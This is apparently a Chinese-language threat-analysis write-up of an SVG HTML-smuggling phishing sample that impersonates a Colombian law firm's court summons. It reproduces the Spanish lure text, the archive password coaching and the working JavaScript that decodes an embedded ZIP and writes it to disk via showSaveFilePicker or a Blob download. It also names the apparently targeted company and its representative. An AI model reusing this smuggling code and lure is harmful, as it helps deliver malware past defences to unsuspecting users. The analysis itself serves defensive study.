# [sample] SVG_Smuggling_DemandaJudicial_d2f80aec（司法传票 SVG HTML 走私钓鱼样本：`<foreignObject>` 渲染哥伦比亚诉讼通知、明文解压口令引导与 `showSaveFilePicker` 绕过下载拦截剖析）

* **攻击类型**：其他用户行为诱骗（SVG HTML 走私投递与加密压缩包诱导执行） · 利用自包含 SVG 矢量图内嵌 `<foreignObject>` XHTML 司法传票页面，以诉讼恐吓与明文解压口令诱导受害者保存加密 ZIP 并手工解压运行内含恶意 `.js` 脚本
* **活跃时间与地区**：2026-10-20 首次捕获 · 面向拉丁美洲 / 哥伦比亚企业用户（网页正文采用西班牙语，仿冒哥伦比亚律所 `METHALER ZAMBRANO ABOGADOS` 与企业税号 `NIT 900124005`） · 样本文件大小 `173,384` 字节（纯文本自包含离线 SVG）；原始单样本档案未披露具体受害人数与涉案金额
* **涉事软件与样本**：
  * **伪装主体与受害目标**：伪装律所及机构 `METHALER ZAMBRANO ABOGADOS / CENTRO DE CONSULTAS JUDICIALES`；定向针对企业 `PAZ PAZ S.A.S.`（法定代表人 `FERNANDO PAZ BAUTISTA`，证件/税号 `C.C. / NIT 900124005`）
  * **恶意载体与内嵌载荷**：外层载体 `DEMANDA_JUDICIAL_900124005.svg`（页面标题 `Notificación Judicial — Radicado 900124005`）；隐藏 `<text id="d">` 节点内藏 Base64 编码的加密 ZIP（释放文件名 `EXPEDIENTE_900124005.zip`，解压口令 `900124005`，内部封存恶意脚本 `DEMANDA_JUDICIAL_900124005.js`）
  * **恶意家族与手法标签**：`SVG_HTML_Smuggling`（HTML Smuggling / Password-Protected Archive Coaching）
  * **网络与域名特征**：全自包含离线 SVG，无外链钓鱼域名或下载 URL（仅含 XHTML 命名空间声明 `http://www.w3.org/1999/xhtml`）
  * **SHA-256**：`d2f80aec3e0958788b60c90441d1ec800b4619e014fd36cfa7511b0c39326c0e`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SVG_HTML_Smuggling_d2f80aec3e09_d2f80aec3e0958788b60c90441d1ec800b4619e014fd36cfa7511b0c39326c0e.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SVG_HTML_Smuggling_d2f80aec3e095878.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：SVG 载体投递与 `<foreignObject>` 高仿司法传票渲染

* **行为序列与强迫交互**：
  1. 攻击者通过邮件附件或其他文档通道向目标企业投递名为 `DEMANDA_JUDICIAL_900124005.svg` 的矢量图像文件，绕过针对 `.exe`、`.js`、`.zip` 或传统 `.html` 附件的邮件网关拦截。
  2. 当受害者在浏览器中打开该 `.svg` 文件时，内嵌的 `<foreignObject>` 与 `<body xmlns="http://www.w3.org/1999/xhtml">` 渲染出深蓝抬头（`#1b2a4a`）与猩红分界线（`#8b1e1e`）的正式法律文书版面，标注“已立案司法诉讼通知（`NOTIFICACIÓN JUDICIAL — DEMANDA RADICADA`）”，并精准列出企业名称、法人代表及税号信息以制造法律威慑与紧迫感。
  3. 页面在信息表格末行直接给出加密压缩包解压密码 `Clave del documento: 900124005`，并配合按钮下方提示文字，指导受害者点击猩红色按钮 `VISUALIZACIÓN DEL PROCESO` 下载并双击打开压缩包。
* **真实诱骗原话 / 界面文案**：

> **【SVG 内嵌 XHTML 司法诉讼通知界面文案（`DEMANDA_JUDICIAL_900124005.svg`）】**
> * 浏览器标签标题：`"Notificación Judicial — Radicado 900124005"`（西班牙语：“司法通知 — 案号 900124005”）
> * 顶部抬头与副标题：`"METHALER ZAMBRANO ABOGADOS"` / `"CENTRO DE CONSULTAS JUDICIALES"`（西班牙语：“METHALER ZAMBRANO 律师事务所 / 司法查询中心”）
> * 正文主标题：`"NOTIFICACIÓN JUDICIAL — DEMANDA RADICADA"`（西班牙语：“司法通知 — 已立案诉讼”）
> * 定向信息字段：`"Representante legal: FERNANDO PAZ BAUTISTA"`（“法定代表人：FERNANDO PAZ BAUTISTA”） · `"C.C. / NIT: 900124005"`（“身份证号 / 税号：900124005”） · `"Empresa: PAZ PAZ S.A.S."`（“企业：PAZ PAZ S.A.S.”） · `"Clave del documento: 900124005"`（“文件密码：900124005”）
> * 行动按钮：`"VISUALIZACIÓN DEL PROCESO"`（西班牙语：“查看诉讼卷宗”）
> * 解压与运行指引：`"Haga clic en el botón para guardar el expediente digital (EXPEDIENTE_900124005.zip). Guárdelo, ábralo con doble clic y digite la clave del documento indicada arriba."`（西班牙语：“点击按钮保存电子卷宗（EXPEDIENTE_900124005.zip）。保存后双击打开并输入上方所示的文件密码。”）

#### 阶段 2：HTML 走私本地解码与 `showSaveFilePicker` 写盘绕过

* **行为序列与强迫交互**：
  1. 受害者点击 `VISUALIZACIÓN DEL PROCESO`（`id="btn"`）后，SVG 内置 `<script>` 读取隐藏节点 `<text id="d" style="display:none">` 中的大段 Base64 编码字符串（`UEsDB...`，解码首部为 `PK` 压缩包魔数），在浏览器内存中使用 `atob()` 与 `Uint8Array` 还原为完整 ZIP 二进制字节流，全程不向外部服务器发起文件下载请求。
  2. 脚本优先检测现代浏览器 File System Access API（`window.showSaveFilePicker`）：若可用，则直接弹出系统级“另存为”文件选择器（默认文件名 `EXPEDIENTE_900124005.zip`）并通过 `createWritable().write(arr)` 直接将加密 ZIP 写入本地磁盘，从而绕过依赖传统 HTTP 下载流的网络代理审计与部分浏览器下载通道监控。
  3. 若当前浏览器不支持 `showSaveFilePicker`，脚本自动回落至 `URL.createObjectURL(new Blob([arr], {type: 'application/octet-stream'}))`，动态向隐藏 `<div id="zona">` 注入带 `download="EXPEDIENTE_900124005.zip"` 属性的 `<a>` 标签并触发 `a.click()`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外弹窗话术（复用系统原生“文件保存”对话框及阶段 1 页面操作引导）。

#### 阶段 3：口令引导解压与 `DEMANDA_JUDICIAL_900124005.js` 载荷落地

* **行为序列与强迫交互**：
  1. 受害者依页面指令找到刚保存的加密压缩包 `EXPEDIENTE_900124005.zip` 并双击打开，输入页面提供的明文口令 `900124005` 完成解密。由于压缩包受密码保护，终端静态附件扫描器在落地前难以直接解开内部结构。
  2. 解压后包内释放恶意脚本文件 `DEMANDA_JUDICIAL_900124005.js`，诱导受害者进一步双击运行以在宿主操作系统上执行后续恶意载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外话术（依赖阶段 1 界面中的 `"ábralo con doble clic y digite la clave del documento indicada arriba"` 指导完成解密与打开）。

---

### 真实样本静态逆向与代码对抗特征

* **纯文本自包含结构**：
  * 全文件大小 `173,384` 字节（`1,749` 行 XML/SVG 文本，可打印字符比例 `0.999`），无外部脚本或远程载荷依赖；整个页内表单与加密负载全部封装于单一 `.svg` 文件中。
* **隐藏载荷节点与 `<foreignObject>` XHTML 渲染代码实证**：
```xml
<text id="d" x="0" y="0" style="display:none">UEsDBBQAAQAIAJGkVF3JE04dD+wBADijAgAdAAAAREVNQU5EQV9KVURJQ0lBTF85MDAxMjQwMDUuanM...</text>
<foreignObject x="0" y="0" width="760" height="700">
<body xmlns="http://www.w3.org/1999/xhtml">
  <!-- 冒充 METHALER ZAMBRANO ABOGADOS 司法查询中心与定向诉讼字段 -->
  <a id="btn" class="btn" href="#">VISUALIZACIÓN DEL PROCESO</a>
  <div id="zona" style="display:none"></div>
</body>
</foreignObject>
```
* **`showSaveFilePicker` 优先写盘与 `Blob` 降级走私脚本**：
```javascript
document.documentElement.setAttribute('data-vivo', '1');
document.getElementById('btn').addEventListener('click', function (e) {
  e.preventDefault();
  var b64 = document.getElementById('d').textContent.replace(/\s+/g, '');
  var bin = atob(b64);
  var arr = new Uint8Array(bin.length);
  for (var i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
  if (window.showSaveFilePicker) {
    window.showSaveFilePicker({suggestedName: 'EXPEDIENTE_900124005.zip'}).then(function (h) {
      return h.createWritable().then(function (w) {
        return w.write(arr).then(function () { return w.close(); });
      });
    }).then(function () {
      document.documentElement.setAttribute('data-guardado', '1');
    }).catch(function () {});
  } else {
    var url = URL.createObjectURL(new Blob([arr], {type: 'application/octet-stream'}));
    var a = document.createElementNS('http://www.w3.org/1999/xhtml', 'a');
    a.href = url;
    a.setAttribute('download', 'EXPEDIENTE_900124005.zip');
    document.getElementById('zona').appendChild(a);
    a.click();
    setTimeout(function () { URL.revokeObjectURL(url); }, 4000);
  }
});
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于真实落地 SVG 样本的静态逆向分析整理；SVG 内嵌 XHTML 命名空间与动态元素创建接口引用 [http://www.w3.org/1999/xhtml](http://www.w3.org/1999/xhtml)）。
* **真实下载样本**：
  * **SHA-256**：`d2f80aec3e0958788b60c90441d1ec800b4619e014fd36cfa7511b0c39326c0e`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SVG_HTML_Smuggling_d2f80aec3e09_d2f80aec3e0958788b60c90441d1ec800b4619e014fd36cfa7511b0c39326c0e.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SVG_HTML_Smuggling_d2f80aec3e095878.svg`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\d2f80aec3e095878\d2f80aec3e0958788b60c90441d1ec800b4619e014fd36cfa7511b0c39326c0e.svg`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\d2f80aec3e095878\d2f80aec3e0958788b60c90441d1ec800b4619e014fd36cfa7511b0c39326c0e.zip`（归档解压密码 `infected`）
